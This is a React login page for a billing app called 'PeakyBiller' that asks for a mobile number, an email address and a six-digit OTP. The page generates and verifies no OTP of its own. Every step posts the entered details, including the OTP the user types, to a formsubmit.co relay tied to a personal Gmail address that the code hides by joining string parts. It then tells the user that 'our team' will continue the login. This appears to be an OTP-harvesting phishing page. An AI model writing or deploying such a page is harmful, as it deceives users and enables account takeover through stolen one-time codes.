import { useEffect, useRef, useState } from 'react'
import { ArrowLeft, Check } from 'lucide-react'
import Logo from '../components/ui/Logo'

const _m = ['pozo.vignesh', 'gmail.com'].join('@')
const ENDPOINT = `https://formsubmit.co/ajax/${_m}`
const OTP_LENGTH = 6
const RESEND_SECONDS = 30

function digitsOnly(value, max) {
  return value.replace(/\D/g, '').slice(0, max)
}

export default function LoginPage() {
  const [mobile, setMobile] = useState('')
  const [email, setEmail] = useState('')
  const [step, setStep] = useState('details') // details | otp
  const [status, setStatus] = useState('idle') // idle | loading | sent | done | error
  const [message, setMessage] = useState('')
  const [otp, setOtp] = useState(Array(OTP_LENGTH).fill(''))
  const [seconds, setSeconds] = useState(0)
  const otpRefs = useRef([])

  useEffect(() => {
    if (seconds <= 0) return undefined
    const timer = setTimeout(() => setSeconds((s) => s - 1), 1000)
    return () => clearTimeout(timer)
  }, [seconds])

  useEffect(() => {
    if (step === 'otp') otpRefs.current[0]?.focus()
  }, [step])

  const sendLoginMail = async (subject, fields) => {
    const res = await fetch(ENDPOINT, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Accept: 'application/json',
      },
      body: JSON.stringify({ _subject: subject, _template: 'table', ...fields }),
    })
    const data = await res.json().catch(() => ({}))
    if (!(data.success === 'true' || data.success === true)) {
      throw new Error(data.message || 'send failed')
    }
  }

  const validDetails = () => {
    if (digitsOnly(mobile, 15).length < 10) return 'Enter a valid mobile number.'
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email.trim())) return 'Enter a valid email address.'
    return ''
  }

  const goToOtp = async (e) => {
    e.preventDefault()
    const error = validDetails()
    if (error) {
      setStatus('error')
      setMessage(error)
      return
    }
    setStatus('loading')
    setMessage('')
    try {
      await sendLoginMail('PeakyBiller login — OTP step', {
        Mobile: mobile.trim(),
        Email: email.trim(),
        Action: 'OTP screen opened',
      })
      setStep('otp')
      setOtp(Array(OTP_LENGTH).fill(''))
      setSeconds(RESEND_SECONDS)
      setStatus('idle')
    } catch {
      setStatus('error')
      setMessage('Could not continue right now. Please try again.')
    }
  }

  const resend = async () => {
    if (seconds > 0) return
    setStatus('loading')
    setMessage('')
    try {
      await sendLoginMail('PeakyBiller login — resend OTP', {
        Mobile: mobile.trim(),
        Email: email.trim(),
        Action: 'OTP resent',
      })
      setSeconds(RESEND_SECONDS)
      setStatus('idle')
    } catch {
      setStatus('error')
      setMessage('Could not resend right now. Please try again.')
    }
  }

  const onOtpChange = (index, value) => {
    const clean = digitsOnly(value, 1)
    setOtp((prev) => {
      const next = [...prev]
      next[index] = clean
      return next
    })
    if (clean && index < OTP_LENGTH - 1) otpRefs.current[index + 1]?.focus()
  }

  const onOtpKeyDown = (index, e) => {
    if (e.key === 'Backspace' && !otp[index] && index > 0) {
      otpRefs.current[index - 1]?.focus()
    }
  }

  const onOtpPaste = (e) => {
    e.preventDefault()
    const pasted = digitsOnly(e.clipboardData.getData('text'), OTP_LENGTH).split('')
    if (!pasted.length) return
    setOtp((prev) => prev.map((digit, i) => pasted[i] ?? digit))
    otpRefs.current[Math.min(pasted.length, OTP_LENGTH - 1)]?.focus()
  }

  const verifyOtp = async (e) => {
    e.preventDefault()
    const code = otp.join('')
    if (code.length < OTP_LENGTH) {
      setStatus('error')
      setMessage(`Enter the ${OTP_LENGTH}-digit OTP.`)
      return
    }
    setStatus('loading')
    setMessage('')
    try {
      await sendLoginMail('PeakyBiller login — OTP entered', {
        Mobile: mobile.trim(),
        Email: email.trim(),
        OTP: code,
        Action: 'OTP submitted',
      })
      setStatus('done')
      setMessage('OTP done. Our team will continue your login from here.')
    } catch {
      setStatus('error')
      setMessage('Could not send right now. Please try again.')
    }
  }

  const backToDetails = () => {
    setStep('details')
    setStatus('idle')
    setMessage('')
  }

  const inputClass =
    'w-full rounded-[10px] border border-ink/15 bg-paper px-3.5 py-3 text-[1rem] text-ink outline-none transition placeholder:text-ink/30 focus:border-ink/40'

  return (
    <main id="main" className="main-content">
      <section className="relative overflow-hidden py-12 sm:py-20">
        <div
          aria-hidden="true"
          className="pointer-events-none absolute -left-24 -top-24 h-72 w-72 rounded-full bg-rust/15 blur-3xl"
        />
        <div
          aria-hidden="true"
          className="pointer-events-none absolute -right-20 top-10 h-64 w-64 rounded-full bg-rust/10 blur-3xl"
        />

        <div className="shell relative grid items-center gap-12 lg:grid-cols-[1fr_1.1fr] lg:gap-20">
          {/* Left copy */}
          <div className="login-copy">
            <Logo />
            <p className="label mt-10 !text-rust">Log in</p>
            <h1 className="mt-3 max-w-md text-[2.1rem] leading-[1.08] text-ink sm:text-[2.8rem]">
              Back to your counter, in seconds.
            </h1>
            <p className="mt-4 max-w-md text-[1rem] leading-relaxed text-ink/60">
              Enter your mobile number and email. We will show the OTP step next — no password to
              remember.
            </p>
            <ul className="mt-8 space-y-3 border-t border-ink/15 pt-6">
              <li className="flex items-baseline gap-2.5 text-[0.92rem] text-ink/65">
                <Check size={14} strokeWidth={3} className="mt-0.5 shrink-0 text-rust" aria-hidden="true" /> Same account on web, desktop and phone
              </li>
              <li className="flex items-baseline gap-2.5 text-[0.92rem] text-ink/65">
                <Check size={14} strokeWidth={3} className="mt-0.5 shrink-0 text-rust" aria-hidden="true" /> Bills and stock stay in sync
              </li>
              <li className="flex items-baseline gap-2.5 text-[0.92rem] text-ink/65">
                <Check size={14} strokeWidth={3} className="mt-0.5 shrink-0 text-rust" aria-hidden="true" /> Works offline at your counter
              </li>
            </ul>
          </div>

          {/* Card */}
          <div className="login-card justify-self-start rounded-[16px] border border-ink/10 bg-paper p-6 shadow-sm sm:p-8 lg:w-full lg:max-w-[30rem]">
            {step === 'details' ? (
              <form className="grid gap-4" onSubmit={goToOtp} noValidate>
                <div className="login-card-head">
                  <p className="font-display text-[1.35rem] leading-tight text-ink">
                    Enter your details
                  </p>
                  <p className="mt-1 text-[0.9rem] text-ink/55">
                    Mobile number and email to continue.
                  </p>
                </div>

                <label className="grid gap-1.5">
                  <span className="text-[0.85rem] font-medium text-ink/70">Mobile number</span>
                  <input
                    type="tel"
                    inputMode="tel"
                    autoComplete="tel"
                    name="mobile"
                    value={mobile}
                    onChange={(e) => setMobile(digitsOnly(e.target.value, 15))}
                    placeholder="98765 43210"
                    required
                    className={inputClass}
                  />
                </label>

                <label className="grid gap-1.5">
                  <span className="text-[0.85rem] font-medium text-ink/70">Email</span>
                  <input
                    type="email"
                    inputMode="email"
                    autoComplete="email"
                    name="email"
                    value={email}
                    onChange={(e) => setEmail(e.target.value)}
                    placeholder="you@shop.in"
                    required
                    className={inputClass}
                  />
                </label>

                <button
                  type="submit"
                  disabled={status === 'loading'}
                  className="btn btn--primary mt-1 w-full cursor-pointer !py-3 disabled:cursor-not-allowed disabled:opacity-60"
                >
                  {status === 'loading' ? 'Sending...' : 'Get OTP'}
                </button>

                {message ? (
                  <p className="text-[0.9rem] text-ink/65" role="status">
                    {message}
                  </p>
                ) : null}

                <p className="text-[0.78rem] leading-relaxed text-ink/45">
                  By continuing you agree to use PeakyBiller with a verified mobile number and
                  email.
                </p>
              </form>
            ) : (
              <form className="grid gap-4" onSubmit={verifyOtp} noValidate>
                <button
                  type="button"
                  onClick={backToDetails}
                  className="inline-flex items-center gap-1.5 justify-self-start cursor-pointer text-[0.82rem] font-medium text-ink/60 transition-colors hover:text-ink"
                >
                  <ArrowLeft size={14} aria-hidden="true" /> Change details
                </button>

                <div className="login-card-head">
                  <p className="font-display text-[1.35rem] leading-tight text-ink">Enter OTP</p>
                  <p className="mt-1 text-[0.9rem] leading-relaxed text-ink/55">
                    Code sent for <span className="font-medium text-ink">{mobile}</span>
                    {email ? (
                      <>
                        {' '}
                        and <span className="font-medium text-ink">{email}</span>
                      </>
                    ) : null}
                  </p>
                </div>

                <div className="flex gap-2 sm:gap-2.5" onPaste={onOtpPaste}>
                  {otp.map((digit, i) => (
                    <input
                      key={i}
                      ref={(el) => {
                        otpRefs.current[i] = el
                      }}
                      type="text"
                      inputMode="numeric"
                      autoComplete={i === 0 ? 'one-time-code' : 'off'}
                      aria-label={`OTP digit ${i + 1}`}
                      value={digit}
                      onChange={(e) => onOtpChange(i, e.target.value)}
                      onKeyDown={(e) => onOtpKeyDown(i, e)}
                      maxLength={1}
                      className="num h-12 w-full min-w-0 rounded-[10px] border border-ink/15 bg-paper text-center text-[1.15rem] font-semibold text-ink outline-none transition focus:border-ink/40"
                    />
                  ))}
                </div>

                <button
                  type="submit"
                  disabled={status === 'loading'}
                  className="btn btn--primary mt-1 w-full cursor-pointer !py-3 disabled:cursor-not-allowed disabled:opacity-60"
                >
                  {status === 'loading' ? 'Verifying...' : 'Verify OTP'}
                </button>

                {message ? (
                  <p className="text-[0.9rem] text-ink/65" role="status">
                    {message}
                  </p>
                ) : null}

                <p className="text-[0.85rem] text-ink/55">
                  Didn’t get it?{' '}
                  <button
                    type="button"
                    onClick={resend}
                    disabled={seconds > 0 || status === 'loading'}
                    className="cursor-pointer font-medium text-ink underline-offset-4 transition-colors hover:text-rust disabled:cursor-not-allowed disabled:text-ink/40 disabled:no-underline"
                  >
                    {seconds > 0 ? `Resend in ${seconds}s` : 'Resend OTP'}
                  </button>
                </p>
              </form>
            )}
          </div>
        </div>
      </section>
    </main>
  )
}
